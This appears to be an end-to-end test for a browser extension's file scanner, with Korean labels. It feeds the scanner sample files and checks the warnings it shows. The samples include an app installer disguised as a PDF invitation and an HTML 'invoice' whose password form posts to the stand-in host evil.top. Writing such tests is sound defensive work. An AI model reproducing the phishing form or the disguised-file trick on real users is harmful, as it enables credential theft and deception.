/** 파일 검사 */
import { writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { check, sleep } from './common.mjs';
import { zip } from './samples.mjs';

export default async function (t) {
  const { evaluate, extId, light, open, profile, send } = t;

  // 파일 검사: 이름을 꾸민 앱 설치 파일은 위험, 보통 글 파일은 조용함
  const filePage = await open(`chrome-extension://${extId}/file.html`);
  await light(filePage);
  await sleep(800);
  for (let i = 0; i < 60 && !(await evaluate(filePage, "!!document.querySelector('input[type=file]')")); i++) await sleep(250);
  const checkFile = async (name, data) => {
    const path = join(profile, name);
    writeFileSync(path, data);
    const { result: doc } = await send('DOM.getDocument', {}, filePage);
    const { result: input } = await send('DOM.querySelector', { nodeId: doc.root.nodeId, selector: 'input[type=file]' }, filePage);
    await send('DOM.setFileInputFiles', { files: [path], nodeId: input.nodeId }, filePage);
    for (let i = 0; i < 40; i++) {
      await sleep(250);
      const done = await evaluate(
        filePage,
        `document.querySelector('.picked .name')?.textContent === ${JSON.stringify(name)} && (document.querySelector('.result h2, .error')?.textContent ?? '')`,
      );
      if (done) return done;
    }
    return '결과 없음';
  };
  const apkVerdict = await checkFile('청첩장.pdf.apk', zip('AndroidManifest.xml', Buffer.from('broken')));
  check('파일 검사: 문서로 꾸민 앱 설치 파일', apkVerdict.includes('위험한 파일'), apkVerdict);
  if (process.env.E2E_SHOTS) {
    await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 900, deviceScaleFactor: 1, mobile: false }, filePage);
    const fs = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
    writeFileSync('e2e-file.png', Buffer.from(fs.result.data, 'base64'));
  }
  const txtVerdict = await checkFile('회의록.txt', Buffer.from('회의록'));
  check('파일 검사: 보통 파일은 조용함', txtVerdict.includes('못 찾았습니다'), txtVerdict);

  const unread = await evaluate(filePage, "document.querySelector('.result').textContent.includes('파일 속 글은 읽지 않았습니다')");
  check('파일 검사: 속 내용은 읽지 않았음을 알림', unread === true);
  const webVerdict = await checkFile('청구서.html', Buffer.from('<form action="https://evil.top"><input type="password"></form>'));
  check('파일 검사: 파일로 온 로그인 화면', webVerdict.includes('조심'), webVerdict);
  const heic = await checkFile('IMG_0412.HEIC', Buffer.concat([Buffer.from([0, 0, 0, 24]), Buffer.from('ftypheic'), Buffer.alloc(400)]));
  const nothing = await checkFile('빈사진.jpg', Buffer.alloc(0));
  const noBroken = await evaluate(filePage, "!document.querySelector('.preview')");
  check('열지 못하는 사진: 까닭을 알리고 깨진 그림을 남기지 않음', heic.includes('HEIC') && nothing.includes('빈 파일') && noBroken, `${heic} / ${nothing}`);

  const seenFiles = new Set((await send('Target.getTargets')).result.targetInfos.map((t) => t.targetId));

  // 뒤 시험이 이어서 씀
  Object.assign(t, { filePage, seenFiles });
}
